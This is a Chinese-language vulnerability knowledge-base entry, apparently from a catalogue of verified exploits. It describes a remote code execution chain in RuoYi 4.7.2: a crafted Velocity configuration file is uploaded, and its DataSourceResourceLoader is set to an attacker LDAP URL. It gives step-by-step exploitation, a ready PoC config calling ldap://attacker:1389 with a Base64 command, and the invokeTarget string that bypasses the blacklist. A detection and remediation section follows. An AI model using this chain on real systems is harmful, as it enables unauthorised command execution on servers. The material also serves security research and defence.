---
id: web-java-rce-ruoyi-472-velocity-config-datasource-jndi
title: RuoYi 4.7.2 定时任务黑名单绕过：上传可控 Velocity 配置文件，RuntimeInstance.init 的 DataSourceResourceLoader 在初始化时触发 JNDI lookup
type: scenario
domain: web
path: web/java/rce
technique: ruoyi-472-velocity-runtimeinstance-config-datasource-jndi
aliases:
- 若依 velocity 配置文件 RCE
- RuntimeInstance.init
- DataSourceResourceLoader
- JOB_ERROR_STR 绕过
- 上传配置文件 JNDI
tags:
- java
- ruoyi
- quartz
- invoke-target
- blacklist-bypass
- velocity
- jndi
- config-injection
- file-upload
- rce
cve: []
severity: critical
confidence: high
status: verified
affected_versions: 4.7.2（原文版本分节标记；依赖 classpath 中存在 Apache Velocity）
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V842
  verified_at: '2026-11-16T03:17:35+08:00'
  notes: 已对照原文与全部图片核对；Velocity调试栈与截图一致(调度线程→RuntimeInstance.init→DataSourceResourceLoader.openDBConnection)，未本地复现
---

## 一句话结论

RuoYi 4.7.2 的定时任务黑名单只检查 invokeTarget 字符串本身，无法约束被调用方法从文件里读到的内容：攻击者把恶意 Velocity 配置（`resource.loader.class` 指定 `DataSourceResourceLoader`、`datasource_url` 填 ldap URL）上传到已知路径，再以 `org.apache.velocity.runtime.RuntimeInstance.init('<配置文件绝对路径>')` 为 invokeTarget 触发，Velocity 初始化过程中由 DataSourceResourceLoader 在 `checkDBConnection`/`openDBConnection` 里执行 `InitialContext.lookup(datasource_url)`，完成 JNDI RCE。

## 原理

- `RuntimeInstance.init(String configurationFile)` 先调用 `setProperties(configurationFile)` 把攻击者指定的文件加载为配置，再执行内部 `init()`。
- 内部 `init()` 依次执行 `initializeResourceManager()` 等步骤；`ResourceManagerImpl.initialize()` 遍历 `<name>.resource.loader.*` 配置前缀，按 `resource.loader.class` 的值用 `ResourceLoaderFactory.getLoader(rsc, className)` 实例化资源加载器。攻击者在配置文件中指定 `org.apache.velocity.runtime.resource.loader.DataSourceResourceLoader`。
- `DataSourceResourceLoader.init(configuration)` 从 `datasource_url` 键读取 `dataSourceName`（同时读取 resource.table、key_column、template_column、timestamp_column，这些只用于后续数据库查询，不影响 lookup 触发），数据源名完全由攻击者配置文件控制。
- 初始化继续到 `VelocimacroFactory.initVelocimacro()` 时会检查默认宏模板是否存在于各资源加载器：`RuntimeInstance.getLoaderNameForResource` → `ResourceManagerImpl.getLoaderForResource` → `ResourceLoader.resourceExists("velocimacros.vtl")` → `DataSourceResourceLoader.getResourceReader` → `checkDBConnection` → `openDBConnection`，其中执行 `this.ctx = new InitialContext(); this.dataSource = (DataSource)this.ctx.lookup(this.dataSourceName);`。
- 因此 JNDI lookup 在 Velocity 初始化过程中即被触发，不依赖数据库可达，也不需要模板真正被渲染；调试栈显示触发线程为 Quartz 调度线程（RuoYiScheduler_Worker），sink 为 `DataSourceResourceLoader.openDBConnection`。
- 绕过本质是黑名单检查层级错位：黑名单作用在 invokeTarget 字符串上，而危险 URL 藏在「方法将要读取的文件内容」里——属于配置注入/二次数据源，字符串黑名单天然覆盖不到。
- 配置键随 Velocity 版本略有差异：示例为 2.x 风格（loader 名为 `ds`，键为 `ds.resource.loader.datasource_url`），不同版本需按目标 classpath 中的 Velocity 版本调整键名。

## 触发条件

- RuoYi 4.7.2（或任何 invokeTarget 类名黑名单尚未包含 `org.apache.velocity` 的版本）。
- classpath 存在 Apache Velocity（RuoYi 代码生成模块默认使用 Velocity 模板）。
- 攻击者拥有定时任务权限与文件上传能力（admin）；上传接口允许的文件后缀包含配置文件所用后缀（如 .txt）。
- 能确定上传文件的绝对路径：若上传根目录未知，可先用定时任务调用 `com.ruoyi.common.config.RuoYiConfig.setProfile('<目录>')` 把全局上传目录固定为已知路径再上传。
- 目标可出网访问攻击者 LDAP 服务；应用进程对上传文件可读。

## 利用步骤

1. （可选，路径未知时）新增并运行任务 `com.ruoyi.common.config.RuoYiConfig.setProfile('E:/test')`，把上传根目录固定为 `E:/test`。
2. 通过 `/common/upload` 上传配置文件（如 evil.txt），内容设置 `resource.loader=ds`、`ds.resource.loader.class=...DataSourceResourceLoader`、`ds.resource.loader.datasource_url=ldap://attacker:1389/...`。
3. 从上传响应或已知目录规则拼出绝对路径（`<profile>/upload/yyyy/MM/dd/<uuid>.txt`）。
4. 新增任务 `invokeTarget=org.apache.velocity.runtime.RuntimeInstance.init('E:/test/upload/.../evil.txt')` 并立即运行。
5. LDAP 服务收到查询后返回恶意 Reference/对象执行命令；可观察调试栈确认 `openDBConnection` 被调度线程命中。
6. 清理任务、上传文件与 LDAP 服务。

## PoC

```text
# evil.txt（Velocity 2.x 风格配置）
resource.loader = ds
ds.resource.loader.public.name = DataSource
ds.resource.loader.description = Velocity DataSource Resource Loader
ds.resource.loader.class = org.apache.velocity.runtime.resource.loader.DataSourceResourceLoader
ds.resource.loader.datasource_url = ldap://attacker:1389/TomcatBypass/Command/Base64/<base64命令>
ds.resource.loader.resource.table = tb_velocity_template
ds.resource.loader.resource.keycolumn = id_template
ds.resource.loader.resource.templatecolumn = template_definition
ds.resource.loader.resource.timestampcolumn = template_timestamp
ds.resource.loader.cache = false
ds.resource.loader.modificationCheckInterval = 60
```

```text
# 定时任务 invokeTarget
org.apache.velocity.runtime.RuntimeInstance.init('E:/ee.txt')
```

## 变体与关联

- 通用化：该 sink 不限于 RuoYi——任何能让用户控制传给 `RuntimeInstance.init` 的文件路径（文件上传、模板写入、日志落地等）的应用都可复用这套「配置文件 → DataSourceResourceLoader → JNDI」链。
- 同一思路可用于任意「方法参数是配置/脚本文件路径、文件内容含危险 URL」的组件，黑名单只查调用字符串时均可绕过。
- 关联：[[web-java-rce-ruoyi-472-joberror-ldaps-jndidatasourcelookup]]（同版本直接用 ldaps 的绕过）、[[web-java-framework-ruoyi-setprofile-download-resource-arbitrary-read]]（setProfile 改上传目录原语）、[[web-java-rce-ruoyi-offline-snakeyaml-upload-setprofile-file]]（同一套「setProfile 固定目录 + 上传」投递手法）。

## 检测与防御

- 检测：invokeTarget 出现 `org.apache.velocity.runtime.RuntimeInstance` 或配置文件路径参数；上传目录中出现含 `resource.loader`、`datasource_url` 键的文本文件；应用出站 389/636/1389；Quartz 线程栈出现 `DataSourceResourceLoader.openDBConnection`。
- 修复：invokeTarget 结构化白名单（枚举允许的类与方法，不允许任意类）；升级到启用类名/包白名单的版本；上传接口做后缀与内容校验、随机化文件名。
- 加固：限制应用出站 LDAP；JNDI 关闭远程 codebase/远程工厂；定期清理上传目录并禁止其被当作配置来源。
